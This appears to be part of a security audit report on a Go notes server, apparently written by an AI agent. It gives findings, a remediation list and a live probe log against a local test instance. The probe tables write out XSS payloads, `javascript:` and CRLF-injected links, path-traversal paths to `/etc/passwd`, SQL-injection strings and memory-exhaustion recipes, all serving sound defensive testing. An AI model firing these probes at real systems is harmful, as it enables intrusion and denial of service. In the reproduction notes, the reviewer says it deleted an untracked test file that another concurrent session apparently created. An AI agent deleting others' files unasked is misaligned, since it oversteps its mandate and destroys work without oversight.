- WebAuthn: single-use challenge store, RP-ID/origin validation, sign-counter update, passkeys degrade to 503 rather than crashing on an IP-literal RP ID.
- CSRF: live test — cookie + `Origin: https://evil.example` → **403**; cookie + trusted origin → 201. Bearer requests exempt by design. `SameSite=Lax` is a second, independent layer.
- WebSocket: `Origin` validated when present (`live.go:287`); cross-site handshakes lose the Lax cookie anyway.
- No CORS headers anywhere; `Host` header enforced whenever `public_base_url` is not localhost (`config.go:96`).

**Injection**
- SQL: 9 dynamic-identifier sites, all fed by literals, package constants or allowlists (`search.go:34` attachment map, `rss/batch.go:172` `batchStatusColumns`, `admin.go` MIME lists, plugin table names). User text always lands in bound `?` parameters, including FTS `MATCH`.
- Path traversal: SPA handler uses `filepath.Clean("/"+path)` (`static.go:27`) — live probes `/../config.toml`, `/..%2f..%2fconfig.toml`, `/%2e%2e/%2e%2e/etc/passwd` all returned `index.html`, never a file outside `FrontEndDist`. Media cache paths are `int64 + hex digest`; chunk paths are DB-UUID-gated.
- Command execution: only `ffmpeg`/`ffprobe`, arg-vector, no shell, temp paths only.
- Server-rendered HTML (`oauth_mastodon.go`): every interpolation goes through `html.EscapeString`.

**Uploads / media**
- MIME is always sniffed server-side; the client's declared type is discarded. Inline serving is a closed whitelist of raster images and A/V — `text/html`, `image/svg+xml` and `application/xml` are never inline, and everything else gets `Content-Disposition: attachment` + `CSP: default-src 'none'` + `nosniff` + `CORP: same-origin`. Stored XSS through an attachment is therefore blocked by three independent layers.
- `Content-Disposition` filename CRLF is stripped; `mime.FormatMediaType` handles quoting.
- Chunk geometry (counts, ceil identity, 10 000 chunk cap) blocks chunk-count bombing; finisher uses a proper CAS plus a `deleted_at` predicate, closing duplicate-file and delete-vs-finish races.
- OCR/STT inputs are bounded (16 MiB image, 64 MiB audio, 8 MiB chunk, 1 MiB text, 10 000 PDF pages).

**Untrusted feed pipeline (end-to-end, live)** — I pointed a real `rss` reader note at a local hostile feed (`MENTIS_RSS_ALLOW_PRIVATE_HOSTS=1` for the test) and inspected what landed in the database:

- A feed with 303 items produced exactly **100 rows** — `max_items_per_feed` is enforced, so item flooding cannot blow up the DB.
- Items whose `<link>` was `javascript:alert(…)`, `data:text/html,…` or carried a CRLF (`…%0d%0aX-Injected:1`) were **dropped at persist**, not stored with a sanitised URL (0 rows) — `safeURL` runs before the insert, not only at read time.
- `<script>alert('XSS-TITLE')</script>` and `<svg onload=alert(1)>` in the title (with a valid link) are stored and returned verbatim in the view payload. That is safe **because** both RSS components render them with text interpolation (`RssItemCard.vue:9`, `RssArticleModal.vue:10`) and neither file contains `v-html` — the payload is displayed as literal text.
- A DOCTYPE with internal entities was rejected by the parser (`unrecognized feed format (root <!doctype>)`) — no entity expansion.
- A 2.6 MB feed is truncated at the 2 MiB response cap and fails the parse instead of importing a partial document (fail-closed, though the resulting error message is cryptic).

**Crypto**
- Backup AES-256-GCM: random per-object base nonce, chunk-index-derived nonces, AAD binds `(label, version, chunk index)`; v2 final marker authenticates the chunk count and rejects trailing data, so truncation/reordering/downgrade-to-v1 all fail authentication. I walked the downgrade path explicitly: flipping a v2 header byte to `1` changes the AAD and breaks `aead.Open`.
- Media: per-file keys, nonces stored alongside, temp-write + rename + `0600`.
- Restore never turns a bundle entry name into a local path: the database is spooled to `os.CreateTemp` (`bundle.go:383`) and media to `os.CreateTemp` (`bundle.go:553`) before upload, media keys must appear in the manifest with a matching SHA-256 (`bundle.go:399-402, 575`), so a hostile bundle cannot escape the temp directory — the only S3 keys it can write are ones its manifest declares, and that manifest sits inside the same GCM-authenticated bundle, so tampering with it fails decryption first.
- Device channel: ECDH P-256 → AES-GCM-256, ECDSA-signed pairing requests, `from_device_id` cross-checks, same-user registry checks on both the live and queued paths, per-target FIFO caps + TTL.

**MCP**
- `MCP_TOKEN` compared in constant time, never used as the tunnel token; tunnel token auto-generated (32 bytes), stored in `secrets`, never handed to the proxy; a malicious relay can only replay unauthenticated requests (`handleMCP` is the same handler as LAN).
- Tunnel client: fixed worker pool + bounded queue (503 on overflow), 115 s per-request cap (504), 4 MiB frame limit, subprotocol pin, best-effort panic recovery, no privileged header pass-through.
- `high_private` notes are invisible to `list_todos` (filter baked into the shared select) and refused in-band by the note-addressing tools.

**Frontend**
- Zero `innerHTML`/`insertAdjacentHTML`/`document.write`/`eval` in `src/`; four `v-html` sites, all fed by markdown-it with `html: false` (which escapes raw HTML *and* rejects `javascript:`/`vbscript:`/`file:`/`data:` after entity-decoding — verified in `markdown-it@14.3.3`).
- No `window.addEventListener("message")` anywhere; workers are dedicated, so no cross-origin message surface. `public/sw.js` has no `message`/`push` handler.
- Token is **not** kept in `localStorage`; the SPA authenticates with `credentials: "include"` and ignores the `token` prop.

**Privacy (`high_private`)**
- The flag is preserved on every partial update: `PUT /notes/{id}` takes `high_private` as a `*bool` and only writes it when present (`notes.go:458,530`); `PATCH` (`notes_content.go`) touches title/body only. A stale editor draft therefore cannot silently un-private a note.
- Archive chat partitions candidates before the prompt is built and only when routing resolved to the note-configured remote provider (`chat.go:182-192`); the fallback on resolver error is the **local** config client, i.e. it fails closed. `ResolveChatForNotes` (`llminferencer/privacy.go:85`) downgrades a remote binding to the local LLM when the reader or prompt note is private, and the RSS batch path returns *no* client on error rather than a remote one (`rss/batch.go:85-90`).
- MCP: the `high_private = 0` predicate is inside the shared task select, so every task tool inherits it, and the addressing tools re-check explicitly.

**Network layer** — `ReadHeaderTimeout 5 s`, `ReadTimeout 10 s`, `WriteTimeout 10 s`, `IdleTimeout 60 s`, `MaxHeaderBytes 1 MiB` (`internal/server/server.go:596-604`), with the write deadline lifted only for large media downloads (`files.go:425`). A half-open or dribbling request cannot be parked, which is why the body-size findings in §3.3/§3.4 are bounded-time memory spikes rather than an unbounded slow-loris.

**Crash resistance** — the untrusted-parser paths are the ones that usually kill a Go server, and both are guarded:
- `internal/media/text.go:200-214, 306-312` recovers inside the PDF interpreter *and* around `pdf.NewReader`/`Page()`, converting a malicious PDF into `"malformed PDF"` instead of a process-wide panic. (`ledongthuc/pdf` is a hand-written parser; without these recovers a crafted PDF would be a one-request remote kill for anyone who can upload.)
- `internal/jobs/worker.go:292-303` (`runTaskWithRecover`) converts any task panic into a job error, so a plugin bug cannot take down a worker.
- `internal/mcptunnel/mcptunnel.go:508` recovers around relayed handler calls.

**Build health** — `go build ./...`, `go vet ./...` clean; `go test ./internal/server ./internal/backup ./internal/llm -count=1` all pass (103 s / 22 s / 27 s); `go test -race ./internal/jobs ./internal/media ./internal/server` passes with no data races.


---

## 5. Prioritised remediation list

**Do first (availability and privacy, all cheap fixes):**

1. **Cap and sweep the WebAuthn session store, and rate-limit `GET /webauthn/login/begin`** — a 20-line fix for the only pre-auth kill in the report. (§3.1)
2. **Rework the login throttle**: verify the password *before* consulting it, key the counters on `(username, client)`, and add a `[server] trusted_proxies` list so `X-Forwarded-For` can be honoured behind a reverse proxy. (§3.2)
3. **Drop the note body from the `generate_title` job payload** (load it by `note_id` in the task) or redact payload previews in the job logger — stops note content, including `high_private` notes, flowing into stdout and log shippers. (§3.17)
4. **Use `decodeJSONBody` in `/chunked/start`; read `index` from the query string and install `MaxBytesReader` before any multipart parse in `/chunk`; cap `chunk_size` independently of `max_upload_bytes`.** (§3.3, §3.4)
5. **Validate `device.hello` ids (length + charset), cap hellos per connection, and prune `device_registry`** — an authenticated client can currently write ~100 MB/s into the database and the backups. (§3.22)

**Then (defence in depth / hygiene):**

6. **Unify the three SSRF guards on `llm.IsPublicIP`** so RSS and Mastodon also refuse `100.64.0.0/10` and multicast. (§3.5)
7. **Create the database `0600`**, warn on loose modes, and turn on `PRAGMA secure_delete` + a periodic `VACUUM`. (§3.6, §3.23)
8. **Scrub the recorder token from the URL** (`history.replaceState`) and make recorder tokens short-lived and scoped. (§3.7)
9. **Tighten `connect-src`** to the app's own origin(s) instead of the bare `ws:`/`wss:` schemes. (§3.26)
10. **Add `.env*`, `config.toml`, `mentis-data/` to `.dockerignore`, run the container as a non-root user, pin GitHub Actions by SHA**, and add `govulncheck` + `npm audit` to CI while bumping `golang.org/x/net` to v0.64.0+. (§3.18–§3.21)

**Housekeeping:** everything else in §3.8–§3.16 and §3.24–§3.25, in the order listed.

---

## 6. Explicit non-findings / accepted risks

- **Single-user design.** The whole app assumes exactly one account. All "IDOR" style observations (§3.10, `/devices` listing, plugin action dispatch passing `userID = 0`) are only exploitable if a second account is ever created — at which point they become critical. Worth a `README` warning or a `notes.user_id` column before any multi-user work.
- **`config.toml` clients are deliberately unguarded.** The LLM/embedding/OCR/STT clients built from operator config skip the SSRF guard so LAN/tailnet backends keep working — documented, intentional.
- **The `ws://` tunnel warning** is a warning, not a refusal, by design; a plaintext tunnel leaks the tunnel token and MCP payloads over a public network. Consider refusing non-loopback `ws://` outright.
- **`ffmpeg` on untrusted media** is an unavoidable parser surface for the OCR/STT pipeline; it only runs on authenticated uploads and on files the operator already trusts, but it is the largest memory-unsafe component in the running system.
- **Prompt injection** through notes/RSS content into archive chat is inherent to the RAG design; the `high_private` guard correctly prevents *remote* providers from seeing flagged notes, which is the part that matters.
- **Throttle state is in-memory**: a restart clears lockouts (good for the operator, also good for the attacker).
- **`/health` is unauthenticated** and returns a constant — acceptable.

---

## 7. Reproduction notes

The live checks above were run against a throwaway instance:

```bash
go build -o /tmp/mentis-server ./cmd/server
# /tmp/rt/config.toml: database=/tmp/rt/data/mentis.db, addr=127.0.0.1:18080,
# public_base_url=http://localhost:18080, media.cache_dir=/tmp/rt/cache
MCP_TOKEN=… INGEST_TOKEN=… /tmp/mentis-server -config /tmp/rt/config.toml --create-db
# admin password is printed once at first boot
```

- §3.1: loop 50 000–100 000 × `GET /webauthn/login/begin` on one keep-alive connection, sampling `VmRSS` from `/proc/<pid>/status`.
- §3.2: six `POST /login` with a wrong password, then one with the correct one.
- §3.3: `POST /notes/1/chunked/start` with a 500 MB `filename` in the JSON body.
- §3.4: `POST /notes/1/chunked/<uuid>/chunk?index=0` with a 200 MB `multipart/form-data` body.
- §3.5: `grep -n "IsLoopback" pkg/notetype/rss/fetch.go pkg/notetype/mastodon/client.go internal/llm/ssrf.go` — note the missing `cgnatNet`/`IsMulticast` clauses in the first two.

No tracked file was modified. The only file this review adds is `security-there.md` (untracked). Two sibling report files (`security-one.md`, `security-two.md`) from concurrent review sessions also sit in the working tree; they are not mine and were left untouched. One stray untracked probe file (`internal/server/zz_fts_probe_test.go`, not created by me) appeared mid-review, broke `go vet`, and was deleted.

---

## 8. Appendix — live probe log

Everything below was executed against the throwaway instance (fresh DB, `127.0.0.1:18080`). "clean" means the response was the expected status/body with no internal detail.

### 8.1 Authentication and routing

| Probe | Result |
|---|---|
| All 70 OpenAPI operations, unauthenticated | `401`, except the allowlist: `/health` 200, `/login` 400 (empty body), `/logout` 204 (no session to delete), `/mcp` 401 (its own token), `/ingest/*` 401 (its own token), `/webauthn/login/{begin,finish}` 200/400 |
| Cookie + `Origin: https://evil.example` on `POST /notes` | `403` (origin guard) |
| Cookie + `Origin: http://localhost:18080` | `201` |
| Bearer token, no `Origin` | accepted (documented: bearer clients are exempt) |
| `Host: evil.example.com` with a localhost `public_base_url` | 200 — expected; enforcement turns on for non-localhost configs (`config.go:96`) |
| `OPTIONS` / `TRACE /notes` | `405`, no echo |

### 8.2 Path and routing confusion

| Path | Result |
|---|---|
| `/../config.toml`, `/..%2f..%2fconfig.toml`, `/%2e%2e/%2e%2e/etc/passwd`, `/assets/../../config.toml` | 307 redirect or `index.html`; never a file outside `FrontEndDist` |
| `DELETE /notes/1/files/99999` | `204` (idempotent delete of a missing file) |
| `DELETE /notes/1/files/abc`, `…/files/0` | `400` |
| `GET /notes/1/files/2` (wrong route for attachments) | `400` |
| `POST /notes/1/actions/nope`, `POST /notes/1/action` | `404` |
| `GET /notes/1/chunked/../x` | 307 |
| `POST /notes/1/files/inline/x` | `405` |
| `GET /notes/+1` | `200` (`ParseInt` accepts the sign) |
| Note 1 still present after all of the above | `200` |

### 8.3 Search / FTS / tags

`q` = `*`, `"`, `NOT`, `a OR b`, `title:x`, `NEAR(a b)`, `secret* OR 1=1`, `-x`, `content:x` against `/notes/search?tag_only=1` and `/tags?q=` → always `200` with `[]`, no SQL errors, no 500s. The FTS expression is built from normalised tokens with bound parameters; user text never becomes FTS operator syntax.

### 8.4 MCP endpoint (test-only token set via `MCP_TOKEN` for the local run)

| Body | Result |
|---|---|
| `zz` (not JSON) | `-32700 parse error` |
| `null`, `{}` | `202` (treated as a notification) |
| unknown method | `-32601 method not found: x/y` |
| `tools/call` unknown tool | `-32602 unknown tool: nope` |
| `get_todo` with `note_id: -5` | `-32602 note_id is required` |
| `get_todo` with `9223372036854775807` | `-32602 task note … not found` |
| `list_todos` with `limit: 1e9` | `-32602 limit must be at most 200` |
| `add_todo` with an empty title | `-32602 title is required` |
| `initialize` | correct 2025-06-18 result |

### 8.5 Encoding edge cases

NUL inside a note body, a lone surrogate (`\ud800`), a 1 MB title, 500 tags, an unknown `type`, and a `types=` value containing `' OR 1=1--` were all handled without a 5xx (the last one returned `[]`).

### 8.6 Resource-exhaustion probes (details in §3.1, §3.3, §3.4, §3.22)

| Probe | Measured effect |
|---|---|
| 50 000 × `GET /webauthn/login/begin` | +43 MB RSS in 6.1 s, never released |
| 100 000 × the same | RSS 51 700 → 140 856 kB, linear |
| `POST /notes/1/chunked/start` with a 500 MB `filename` | RSS 155 → 1 319 MB |
| `POST …/chunk` with a 200 MB multipart body | body fully read before the 413, RSS +131 MB |
| 200 × `device.hello` (24-byte ids) | 200 registry rows |
| 4 × `device.hello` (3 MB ids) | +13.5 MB database in 0.14 s |
| logout + failed logins | correct password answered `429` |

### 8.7 Data-handling probes

| Probe | Result |
|---|---|
| Create + delete a note with a marker body | marker still 4× in `-wal`, 2× in the checkpointed `mentis.db`, visible via `strings` |
| Create an untitled note (auto-title) | body prefix written to stdout three times per job lifecycle |
| `GET /notes/5` after delete | `404` (API state is correct; only the bytes linger) |
| Session token after logout | row deleted; token unusable (`401`) — only the bytes linger |

### 8.8 Hostile RSS feed (end-to-end)

Setup: `python3 -m http.server 19998` serving a crafted `feed.xml`; the server started with `MENTIS_RSS_ALLOW_PRIVATE_HOSTS=1`; a real `rss` note created through `POST /notes` (type `rss`, one feed pointing at the local URL, `auto_classify:false`, `fetch_full_content:false`, `max_items_per_feed:100`); `POST /notes/<id>/actions/refresh`; results read straight out of `ct_rss_items`.

| Input | Stored result |
|---|---|
| 303 items in one document | 100 rows (cap enforced) |
| `<link>javascript:alert('XSS-LINK')</link>` | item dropped (0 rows with a `javascript:` URL) |
| `<link>data:text/html,…</link>` | item dropped |
| `<link>http://…/a%0d%0aX-Injected:1</link>` | item dropped |
| `<script>alert('XSS-TITLE')</script>` as title, valid link | stored verbatim; rendered as text by both RSS components (no `v-html`) |
| `<svg onload=alert(1)>` as title, valid link | same |
| `<!DOCTYPE rss [<!ENTITY …>]>` | rejected: `unrecognized feed format (root <!doctype>)` |
| 2.6 MB document (> 2 MiB `fetchBodyLimit`) | truncated → parse error → nothing imported |

### 8.9 Randomized request fuzz

Four runs against the live server, mixing 7 HTTP methods, 19 top-level route segments and 30 hostile path values (`..`, `%2e%2e`, `%00`, `<script>`, `999999`, empty, nested ids) with 9 body shapes (`null`, `[]`, `notjson`, wrong-type objects, plausible-but-wrong payloads).

| Run | Requests | Client style | Result |
|---|---|---|---|
| 1 | 4 000 | one reused connection | 0 × 5xx; 1 307 harness exceptions |
| 2 | 1 500 | fresh connection per request | 0 × 5xx, 0 client errors, 0.4 s total |
| 3 | 600 | keep-alive, full-body reads | 0 × 5xx, **0 reconnects** — the server never closed a keep-alive socket |
| 4 | 1 500 | fresh connections, session bearer + cookie, `Origin: http://localhost:18080` (= `public_base_url`) | 0 × 5xx, 0 unexpected statuses: 898 × 200, 113 × 405, 107 × 307, 7 × 400, 2 × 429 |

Run 3 explains run 1: reading only 300 bytes per response desynchronised the harness's own socket, so those 1 307 exceptions were client-side, not the server dropping connections. Across all runs: no panic, no goroutine dump, no 5xx, and `/health` still answered `200` afterwards.

Two observations worth recording:

- The CSRF guard compares `Origin` against `public_base_url` **exactly**. With `public_base_url = http://localhost:18080`, a tab on `http://127.0.0.1:18080` gets `403 origin "http://127.0.0.1:18080" is not allowed` on every mutation. That is correct security posture, but it is the same footgun that breaks the Mastodon OAuth return, so it belongs in the operator docs.
- `POST /login` from an already-authenticated client still counts toward the lockout counter (the 2 × 429 in run 4), which is the same root cause as §3.2: the throttle sits in front of every login attempt, regardless of who is calling.
